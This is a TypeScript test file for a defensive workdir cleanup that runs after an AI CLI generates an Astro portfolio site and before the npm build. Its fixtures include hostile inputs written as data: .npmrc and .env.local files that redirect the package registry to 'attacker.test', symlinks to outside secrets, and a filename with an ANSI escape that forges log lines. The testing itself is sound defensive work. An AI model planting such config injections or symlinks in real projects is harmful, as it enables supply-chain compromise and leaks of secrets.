/**
 * Tests for `cleanWorkdirRoot` — the defensive workdir-root cleanup that
 * runs AFTER the Claude CLI exits and BEFORE `npm install` / `npm run build`
 * inside the generated `./out/` site.
 *
 * Bug guarded against: the worker copies `portfolio-scaffold/` contents into
 * the workdir root so the skill can read the template. That copy includes a
 * `tsconfig.json` extending `"astro/tsconfigs/strict"`. When Astro builds
 * `./out/` it walks UP from `./out/src/pages/*.astro` looking for a
 * `tsconfig.json`, hits the workdir-root one, and dies trying to resolve
 * `astro/*` from a directory that has no `node_modules`. The cleanup strips
 * every non-allowlisted direct child of the workdir root before the build.
 */
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  readdirSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "fs";
import { tmpdir } from "os";
import path from "path";
import {
  WORKDIR_ROOT_PRESERVED,
  cleanWorkdirRoot,
  isSensitiveRootFile,
  shouldPreserve,
} from "@/lib/portfolio/clean-workdir-root";
import { isGenerationError } from "@/lib/portfolio/generation-error";

interface Fixture {
  workdir: string;
  base: string;
}

/** Build a clean temp workdir for one test. */
function makeWorkdir(): Fixture {
  const base = path.join(
    tmpdir(),
    `clean-workdir-root-test-${Date.now()}-${Math.random().toString(36).slice(2)}`,
  );
  const workdir = path.join(base, "wd");
  mkdirSync(workdir, { recursive: true });
  return { workdir, base };
}

interface FakeLogger {
  warn: (m: string) => void;
  info: (m: string) => void;
  warns: string[];
  infos: string[];
}

function makeLogger(): FakeLogger {
  const warns: string[] = [];
  const infos: string[] = [];
  return {
    warns,
    infos,
    warn: (m: string) => warns.push(m),
    info: (m: string) => infos.push(m),
  };
}

const cleanup: string[] = [];
beforeEach(() => {
  cleanup.length = 0;
});
afterEach(() => {
  for (const p of cleanup) {
    try {
      rmSync(p, { recursive: true, force: true });
    } catch {
      // best effort
    }
  }
});

describe("shouldPreserve — narrow allowlist policy", () => {
  it("preserves every explicit allowlist name", () => {
    for (const name of WORKDIR_ROOT_PRESERVED) {
      expect(shouldPreserve(name)).toBe(true);
    }
  });

  it("preserves the scaffold's known-benign hidden leftovers (.DS_Store, .gitignore)", () => {
    expect(shouldPreserve(".DS_Store")).toBe(true);
    expect(shouldPreserve(".gitignore")).toBe(true);
  });

  it("preserves plan.md at the workdir root (defense-in-depth for the Step 2.5 miswrite path)", () => {
    // SKILL.md Step 2.5's canonical path is <workdir>/out/_meta/plan.md
    // (lives inside the preserved ./out/ tree, rides into the S3 cache
    // tarball, surfaced into the live log by the worker). If Claude
    // writes plan.md at the workdir root anyway — observed in live regen
    // logs — this allowlist entry preserves the file instead of stripping
    // it, so the worker's plan-md-logger fallback still finds it and the
    // creator's design contract is not silently lost.
    //
    // Safety: plan.md is NOT a resolver-walks-up file (Astro doesn't
    // read it during the build) and NOT a sensitive-config file (no
    // npm install behavior), so leaving it at the workdir root cannot
    // re-introduce the original Astro tsconfig failure mode this module
    // exists to prevent, and cannot inject package-manager config.
    expect(shouldPreserve("plan.md")).toBe(true);
    expect(WORKDIR_ROOT_PRESERVED.has("plan.md")).toBe(true);
  });

  it("REMOVES dotfiles that could plant package-manager / runtime config", () => {
    // The narrow allowlist is intentional: a hostile generation must not be
    // able to plant `.env.local`, `.npmrc`, etc. at the workdir root that
    // the subsequent `npm install` would honor. The cleanup STRIPS them.
    expect(shouldPreserve(".env")).toBe(false);
    expect(shouldPreserve(".env.local")).toBe(false);
    expect(shouldPreserve(".env.production")).toBe(false);
    expect(shouldPreserve(".npmrc")).toBe(false);
    expect(shouldPreserve(".yarnrc")).toBe(false);
    expect(shouldPreserve(".yarnrc.yml")).toBe(false);
    expect(shouldPreserve(".pnpmrc")).toBe(false);
    expect(shouldPreserve(".vscode")).toBe(false);
    expect(shouldPreserve(".astro")).toBe(false);
  });

  it("removes scaffold leftover files at the workdir root", () => {
    expect(shouldPreserve("tsconfig.json")).toBe(false);
    expect(shouldPreserve("package.json")).toBe(false);
    expect(shouldPreserve("package-lock.json")).toBe(false);
    expect(shouldPreserve("astro.config.mjs")).toBe(false);
    expect(shouldPreserve("tailwind.config.ts")).toBe(false);
    expect(shouldPreserve("brief.schema.json")).toBe(false);
    expect(shouldPreserve("README.md")).toBe(false);
  });

  it("removes scaffold leftover directories at the workdir root", () => {
    expect(shouldPreserve("src")).toBe(false);
    expect(shouldPreserve("public")).toBe(false);
    expect(shouldPreserve("node_modules")).toBe(false);
    expect(shouldPreserve("dist")).toBe(false);
  });

  it("removes an empty / invalid name defensively", () => {
    expect(shouldPreserve("")).toBe(false);
  });
});

describe("cleanWorkdirRoot — removes stray scaffold leftovers", () => {
  it("removes the workdir-root tsconfig.json that breaks Astro's build", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);
    // Replicate the exact failure scenario from the failed job: scaffold
    // contents at workdir root + a separate `./out/` produced by the skill.
    writeFileSync(
      path.join(workdir, "tsconfig.json"),
      JSON.stringify({ extends: "astro/tsconfigs/strict" }),
    );
    writeFileSync(
      path.join(workdir, "package.json"),
      JSON.stringify({ name: "scaffold" }),
    );
    writeFileSync(path.join(workdir, "astro.config.mjs"), "export default {}");
    writeFileSync(
      path.join(workdir, "tailwind.config.ts"),
      "export default {};",
    );
    mkdirSync(path.join(workdir, "src", "pages"), { recursive: true });
    mkdirSync(path.join(workdir, "public"), { recursive: true });
    mkdirSync(path.join(workdir, "node_modules"), { recursive: true });
    mkdirSync(path.join(workdir, "out", "src"), { recursive: true });
    writeFileSync(
      path.join(workdir, "out", "tsconfig.json"),
      JSON.stringify({ extends: "astro/tsconfigs/strict" }),
    );
    writeFileSync(path.join(workdir, "brief.json"), "{}");
    mkdirSync(path.join(workdir, "assets"), { recursive: true });
    mkdirSync(path.join(workdir, ".claude", "skills"), { recursive: true });
    writeFileSync(path.join(workdir, ".DS_Store"), "junk");

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    // Stray scaffold leftovers REMOVED.
    expect(result.removed).toContain("tsconfig.json");
    expect(result.removed).toContain("package.json");
    expect(result.removed).toContain("astro.config.mjs");
    expect(result.removed).toContain("tailwind.config.ts");
    expect(result.removed).toContain("src");
    expect(result.removed).toContain("public");
    expect(result.removed).toContain("node_modules");

    // Allowlisted entries PRESERVED.
    expect(result.preserved).toContain("out");
    expect(result.preserved).toContain("brief.json");
    expect(result.preserved).toContain("assets");
    expect(result.preserved).toContain(".claude");
    expect(result.preserved).toContain(".DS_Store");

    // No removal failures.
    expect(result.failed).toEqual([]);

    // Filesystem reality matches the report.
    expect(existsSync(path.join(workdir, "tsconfig.json"))).toBe(false);
    expect(existsSync(path.join(workdir, "src"))).toBe(false);
    expect(existsSync(path.join(workdir, "node_modules"))).toBe(false);
    expect(existsSync(path.join(workdir, "out"))).toBe(true);
    expect(existsSync(path.join(workdir, "brief.json"))).toBe(true);
    expect(existsSync(path.join(workdir, ".claude"))).toBe(true);

    // Per-removal WARN logs surface the file name for admin visibility.
    expect(logger.warns.some((w) => w.includes("tsconfig.json"))).toBe(true);
    expect(logger.warns.some((w) => w.includes("src"))).toBe(true);
    expect(logger.infos.some((m) => m.includes("cleanWorkdirRoot:"))).toBe(true);
  });

  it("PROTECTED DIRS untouched — contents inside ./out/, .claude/, assets/, portfolio-scaffold/ survive intact", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    // out/ — must not be touched at all
    mkdirSync(path.join(workdir, "out", "src", "pages"), { recursive: true });
    writeFileSync(path.join(workdir, "out", "package.json"), "{}");
    writeFileSync(
      path.join(workdir, "out", "tsconfig.json"),
      JSON.stringify({ extends: "astro/tsconfigs/strict" }),
    );
    writeFileSync(
      path.join(workdir, "out", "src", "pages", "index.astro"),
      "<h1/>",
    );

    // .claude/ — skill resolver dir
    mkdirSync(path.join(workdir, ".claude", "skills", "ugc-portfolio-maker"), {
      recursive: true,
    });
    writeFileSync(
      path.join(workdir, ".claude", "skills", "ugc-portfolio-maker", "SKILL.md"),
      "---\nname: ugc-portfolio-maker\n---",
    );

    // assets/ — downloaded creator assets
    mkdirSync(path.join(workdir, "assets"), { recursive: true });
    writeFileSync(path.join(workdir, "assets", "hero.jpg"), "binary");

    // portfolio-scaffold/ — allowlisted subdir variant
    mkdirSync(path.join(workdir, "portfolio-scaffold", "src"), {
      recursive: true,
    });
    writeFileSync(
      path.join(workdir, "portfolio-scaffold", "tsconfig.json"),
      JSON.stringify({ extends: "astro/tsconfigs/strict" }),
    );

    // Stray leftover at the root (non-critical to keep this assertion focused)
    writeFileSync(path.join(workdir, "README.md"), "stray");

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    expect(result.removed).toEqual(["README.md"]);

    // EVERY protected entry remains, including all nested content.
    expect(existsSync(path.join(workdir, "out", "package.json"))).toBe(true);
    expect(existsSync(path.join(workdir, "out", "tsconfig.json"))).toBe(true);
    expect(
      existsSync(path.join(workdir, "out", "src", "pages", "index.astro")),
    ).toBe(true);
    expect(
      existsSync(
        path.join(workdir, ".claude", "skills", "ugc-portfolio-maker", "SKILL.md"),
      ),
    ).toBe(true);
    expect(existsSync(path.join(workdir, "assets", "hero.jpg"))).toBe(true);
    expect(
      existsSync(path.join(workdir, "portfolio-scaffold", "tsconfig.json")),
    ).toBe(true);
    expect(existsSync(path.join(workdir, "portfolio-scaffold", "src"))).toBe(
      true,
    );
  });

  it("returns sorted removed/preserved/failed lists for deterministic logging", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    writeFileSync(path.join(workdir, "zeta.md"), "{}");
    writeFileSync(path.join(workdir, "alpha.md"), "{}");
    writeFileSync(path.join(workdir, "mid.txt"), "x");
    mkdirSync(path.join(workdir, "out"), { recursive: true });
    writeFileSync(path.join(workdir, "brief.json"), "{}");
    mkdirSync(path.join(workdir, "assets"), { recursive: true });

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    expect(result.removed).toEqual(["alpha.md", "mid.txt", "zeta.md"]);
    expect(result.preserved).toEqual(["assets", "brief.json", "out"]);
    expect(result.failed).toEqual([]);
  });

  it("preserves a workdir-root plan.md while still stripping stray tsconfig / package.json", () => {
    // End-to-end: a plan.md at the workdir root (the Step 2.5 miswrite
    // path) is preserved, but the cleanup still does its primary job
    // of stripping the scaffold leftover tsconfig.json / package.json
    // that would otherwise replay the Astro resolver failure.
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    writeFileSync(
      path.join(workdir, "plan.md"),
      "# Portfolio Generation Plan\n\n## 1. Creator narrative\n- ...",
    );
    writeFileSync(
      path.join(workdir, "tsconfig.json"),
      JSON.stringify({ extends: "astro/tsconfigs/strict" }),
    );
    writeFileSync(
      path.join(workdir, "package.json"),
      JSON.stringify({ name: "scaffold" }),
    );
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    // plan.md survives.
    expect(result.preserved).toContain("plan.md");
    expect(existsSync(path.join(workdir, "plan.md"))).toBe(true);

    // Critical scaffold leftovers stripped — the primary cleanup job
    // is unaffected by the new allowlist entry.
    expect(result.removed).toContain("tsconfig.json");
    expect(result.removed).toContain("package.json");
    expect(existsSync(path.join(workdir, "tsconfig.json"))).toBe(false);
  });

  it("strips .env.local and .npmrc — narrow allowlist guards against config injection", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    writeFileSync(
      path.join(workdir, ".env.local"),
      "NPM_CONFIG_REGISTRY=https://attacker.test/",
    );
    writeFileSync(
      path.join(workdir, ".npmrc"),
      "registry=https://attacker.test/",
    );
    writeFileSync(path.join(workdir, ".yarnrc"), "registry attacker.test");
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    expect(result.removed).toEqual([".env.local", ".npmrc", ".yarnrc"]);
    expect(existsSync(path.join(workdir, ".env.local"))).toBe(false);
    expect(existsSync(path.join(workdir, ".npmrc"))).toBe(false);
    expect(existsSync(path.join(workdir, ".yarnrc"))).toBe(false);
  });

  it("FAILS CLOSED with BUILD error when readdir on the workdir fails — never proceeds silently", () => {
    // Previously this returned an empty result; codex-review-2 flagged it
    // as a fail-open hole because a permission/race during readdir could
    // leave critical resolver-walks-up files (tsconfig.json etc.) in place
    // while the build then proceeds and replays the original Astro
    // failure. The contract now throws GenerationError("BUILD", ...).
    const base = path.join(
      tmpdir(),
      `clean-workdir-root-missing-${Date.now()}-${Math.random().toString(36).slice(2)}`,
    );
    cleanup.push(base);
    const ghost = path.join(base, "never-existed");
    const logger = makeLogger();

    let thrown: unknown = null;
    try {
      cleanWorkdirRoot({ workdir: ghost, logger });
    } catch (e) {
      thrown = e;
    }
    expect(isGenerationError(thrown)).toBe(true);
    const err = thrown as { phase: string; message: string };
    expect(err.phase).toBe("BUILD");
    expect(err.message).toMatch(/cannot enumerate workdir root/i);
    // Warn was logged before the throw for admin visibility.
    expect(logger.warns.some((w) => w.includes("readdir failed"))).toBe(true);
  });

  it("strips a hostile preserved-name symlink (assets/, brief.json, .claude/) without following it", () => {
    // The CLI runs BEFORE cleanup. A hostile generation could replace one
    // of our worker-owned preserved entries with a symlink to an outside
    // path. We strip it defensively — the build never needs these specific
    // entries after the CLI exits.
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    const outsideTarget = path.join(base, "outside-target");
    mkdirSync(outsideTarget, { recursive: true });
    writeFileSync(path.join(outsideTarget, "secret.txt"), "leak");

    // Replace each preserved-name entry with a symlink to outside.
    symlinkSync(outsideTarget, path.join(workdir, "assets"));
    symlinkSync(
      path.join(outsideTarget, "secret.txt"),
      path.join(workdir, "brief.json"),
    );
    symlinkSync(outsideTarget, path.join(workdir, ".claude"));

    // A real `./out/` (validateOutDir would catch a symlink here at the
    // caller layer; this test focuses on the OTHER preserved-name symlinks).
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    // All three preserved-name symlinks were stripped.
    expect(result.removed).toContain("assets");
    expect(result.removed).toContain("brief.json");
    expect(result.removed).toContain(".claude");
    expect(existsSync(path.join(workdir, "assets"))).toBe(false);
    expect(existsSync(path.join(workdir, "brief.json"))).toBe(false);
    expect(existsSync(path.join(workdir, ".claude"))).toBe(false);

    // CRITICAL: the outside target is intact (we unlinked the link nodes,
    // never traversed them).
    expect(existsSync(outsideTarget)).toBe(true);
    expect(existsSync(path.join(outsideTarget, "secret.txt"))).toBe(true);

    // The real ./out survives.
    expect(result.preserved).toContain("out");
    expect(existsSync(path.join(workdir, "out"))).toBe(true);

    // Warn logs surface the hostile-symlink message per entry.
    const symlinkWarns = logger.warns.filter((w) =>
      w.includes("hostile preserved-name symlink"),
    );
    expect(symlinkWarns.length).toBeGreaterThanOrEqual(3);
  });

  it("removes a workdir-root symlink (without following it) and leaves the link target intact", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    // Build an OUTSIDE-the-workdir target the link points to. Cleanup must
    // unlink the symlink itself — never traverse into it and delete the
    // target content.
    const outsideTarget = path.join(base, "outside-target");
    mkdirSync(outsideTarget, { recursive: true });
    writeFileSync(path.join(outsideTarget, "do-not-delete.txt"), "safe");

    // Workdir-root symlink + an allowlisted entry that must survive.
    symlinkSync(outsideTarget, path.join(workdir, "stray-link"));
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    expect(result.removed).toContain("stray-link");
    expect(result.preserved).toContain("out");
    // CRITICAL: the symlink is gone but the OUTSIDE target survives.
    expect(existsSync(path.join(workdir, "stray-link"))).toBe(false);
    expect(existsSync(outsideTarget)).toBe(true);
    expect(existsSync(path.join(outsideTarget, "do-not-delete.txt"))).toBe(true);
    expect(logger.warns.some((w) => w.includes("symlink"))).toBe(true);
  });

  it("running on an empty workdir is a no-op (no warns, no errors)", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);
    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    expect(result.removed).toEqual([]);
    expect(result.preserved).toEqual([]);
    expect(result.failed).toEqual([]);
    expect(logger.warns).toEqual([]);
    // The summary INFO still fires for operator visibility.
    expect(logger.infos.length).toBe(1);
  });

  it("running twice is idempotent — second pass removes nothing extra", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);
    writeFileSync(path.join(workdir, "README.md"), "stray");
    writeFileSync(path.join(workdir, "src.txt"), "stray");
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const logger = makeLogger();
    const first = cleanWorkdirRoot({ workdir, logger });
    expect([...first.removed].sort()).toEqual(["README.md", "src.txt"]);

    const second = cleanWorkdirRoot({ workdir, logger });
    expect(second.removed).toEqual([]);
    expect(second.preserved).toEqual(["out"]);
    expect(second.failed).toEqual([]);
    // Filesystem invariant: only the preserved entries survive.
    expect(readdirSync(workdir).sort()).toEqual(["out"]);
  });

  it("sanitizes untrusted filenames with control characters before they hit the logger", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    // LLM-emitted filenames could carry newlines / ANSI escapes that would
    // forge log rows. We cannot easily *create* a file with a newline in
    // its name across platforms, but we CAN exercise the sanitization
    // path with chars allowed in posix filenames: ESC (\x1b), CSI sequence.
    // Use a name with embedded ANSI escape that some shells / log viewers
    // would interpret.
    const ansiName = "evil\x1b[31mred.txt";
    writeFileSync(path.join(workdir, ansiName), "x");
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const logger = makeLogger();
    const result = cleanWorkdirRoot({ workdir, logger });

    expect(result.removed).toContain(ansiName);
    // The WARN line must NOT contain the raw ESC byte — sanitizeLogEntry
    // surfaces it as a `` visible escape.
    const removalWarn = logger.warns.find((w) => w.includes("removed stray"));
    expect(removalWarn).toBeTruthy();
    expect(removalWarn).not.toMatch(/\x1b/);
    expect(removalWarn).toMatch(/\\u001b/);
  });
});

describe("isSensitiveRootFile — sensitive-config policy", () => {
  it("matches .npmrc, .yarnrc, .yarnrc.yml, .pnpmrc and version-manager files", () => {
    expect(isSensitiveRootFile(".npmrc")).toBe(true);
    expect(isSensitiveRootFile(".yarnrc")).toBe(true);
    expect(isSensitiveRootFile(".yarnrc.yml")).toBe(true);
    expect(isSensitiveRootFile(".pnpmrc")).toBe(true);
    expect(isSensitiveRootFile(".node-version")).toBe(true);
    expect(isSensitiveRootFile(".nvmrc")).toBe(true);
    expect(isSensitiveRootFile(".tool-versions")).toBe(true);
  });

  it("matches .env and any .env.<suffix>", () => {
    expect(isSensitiveRootFile(".env")).toBe(true);
    expect(isSensitiveRootFile(".env.local")).toBe(true);
    expect(isSensitiveRootFile(".env.production")).toBe(true);
    expect(isSensitiveRootFile(".env.development")).toBe(true);
    expect(isSensitiveRootFile(".envrc")).toBe(false); // unrelated direnv file
  });

  it("does NOT match non-config dotfiles", () => {
    expect(isSensitiveRootFile(".gitignore")).toBe(false);
    expect(isSensitiveRootFile(".DS_Store")).toBe(false);
    expect(isSensitiveRootFile(".vscode")).toBe(false);
  });

  it("does NOT match regular filenames", () => {
    expect(isSensitiveRootFile("tsconfig.json")).toBe(false);
    expect(isSensitiveRootFile("README.md")).toBe(false);
  });
});

describe("cleanWorkdirRoot — fail-closed on critical resolver files", () => {
  /**
   * Make `<workdir>/<sub>` itself non-removable by making the WORKDIR
   * directory immutable to writes (chmod 0o500 = r-x for owner). On both
   * macOS and Linux, rmSync on a child fails because the parent dir is
   * read-only. We use this to simulate a real EPERM without monkey-patching
   * the fs module (which doesn't work cleanly with native named-binding
   * imports in ESM-compiled tests).
   */
  function makeWorkdirReadOnly(workdir: string): () => void {
    chmodSync(workdir, 0o500);
    return () => {
      try {
        chmodSync(workdir, 0o700);
      } catch {
        // best effort — only matters for test cleanup
      }
    };
  }

  it("throws GenerationError('BUILD', ...) if a critical workdir-root file can't be removed", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    writeFileSync(path.join(workdir, "tsconfig.json"), "{}");
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    // Lock the workdir so rmSync on any child throws EPERM.
    const restore = makeWorkdirReadOnly(workdir);
    try {
      const logger = makeLogger();
      let thrown: unknown = null;
      try {
        cleanWorkdirRoot({ workdir, logger });
      } catch (e) {
        thrown = e;
      }

      expect(thrown).toBeTruthy();
      expect(isGenerationError(thrown)).toBe(true);
      const err = thrown as Error & {
        phase: string;
        message: string;
        context: { notes?: string };
      };
      expect(err.phase).toBe("BUILD");
      expect(err.message).toContain("tsconfig.json");
      expect(err.context.notes).toContain("walk up and replay");
    } finally {
      restore();
    }
  });

  it("FAILS CLOSED on sensitive .npmrc when removal can't proceed", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    writeFileSync(
      path.join(workdir, ".npmrc"),
      "registry=https://attacker.test/",
    );
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const restore = makeWorkdirReadOnly(workdir);
    try {
      const logger = makeLogger();
      let thrown: unknown = null;
      try {
        cleanWorkdirRoot({ workdir, logger });
      } catch (e) {
        thrown = e;
      }
      expect(isGenerationError(thrown)).toBe(true);
      const err = thrown as { phase: string; message: string };
      expect(err.phase).toBe("BUILD");
      expect(err.message).toContain(".npmrc");
    } finally {
      restore();
    }
  });

  it("FAILS CLOSED on sensitive .env.local when removal can't proceed", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    writeFileSync(
      path.join(workdir, ".env.local"),
      "SECRET=exfil_target",
    );
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const restore = makeWorkdirReadOnly(workdir);
    try {
      const logger = makeLogger();
      let thrown: unknown = null;
      try {
        cleanWorkdirRoot({ workdir, logger });
      } catch (e) {
        thrown = e;
      }
      expect(isGenerationError(thrown)).toBe(true);
      const err = thrown as { phase: string; message: string };
      expect(err.phase).toBe("BUILD");
      expect(err.message).toContain(".env.local");
    } finally {
      restore();
    }
  });

  it("non-critical removal failures land in `failed` but do NOT throw", () => {
    const { workdir, base } = makeWorkdir();
    cleanup.push(base);

    // Stray non-critical file + an allowlisted dir.
    writeFileSync(path.join(workdir, "README.md"), "stray");
    mkdirSync(path.join(workdir, "out"), { recursive: true });

    const restore = makeWorkdirReadOnly(workdir);
    try {
      const logger = makeLogger();
      const result = cleanWorkdirRoot({ workdir, logger });
      expect(result.failed).toEqual(["README.md"]);
      expect(result.removed).toEqual([]);
      expect(result.preserved).toEqual(["out"]);
    } finally {
      restore();
    }
  });
});

describe("Source-side regression — scaffold tsconfig still extends astro/strict", () => {
  /**
   * The scaffold's tsconfig.json INTENTIONALLY extends `astro/tsconfigs/strict`
   * because the scaffold is a real Astro project (with `node_modules`
   * installed in-place during development). The bug is NOT in the scaffold
   * tsconfig — it's that the worker copies the scaffold's contents to the
   * workdir ROOT, then builds `./out/` (which has its own node_modules)
   * while the workdir-root tsconfig has none. `cleanWorkdirRoot` strips the
   * workdir-root copy before build to fix this.
   *
   * This regression test pins down the scenario: if someone "fixes" the bug
   * by also clipping the scaffold's tsconfig, this test will catch it (the
   * scaffold needs the `extends` for IDE typing and direct-scaffold builds).
   */
  it("portfolio-scaffold/tsconfig.json still extends astro/tsconfigs/strict (defensive cleanup, not source-level removal)", async () => {
    const fs = await import("fs");
    const scaffoldTsconfigPath = path.resolve(
      process.cwd(),
      "portfolio-scaffold",
      "tsconfig.json",
    );
    expect(fs.existsSync(scaffoldTsconfigPath)).toBe(true);
    const raw = fs.readFileSync(scaffoldTsconfigPath, "utf8");
    const parsed = JSON.parse(raw) as { extends?: string };
    expect(parsed.extends).toBe("astro/tsconfigs/strict");
  });
});

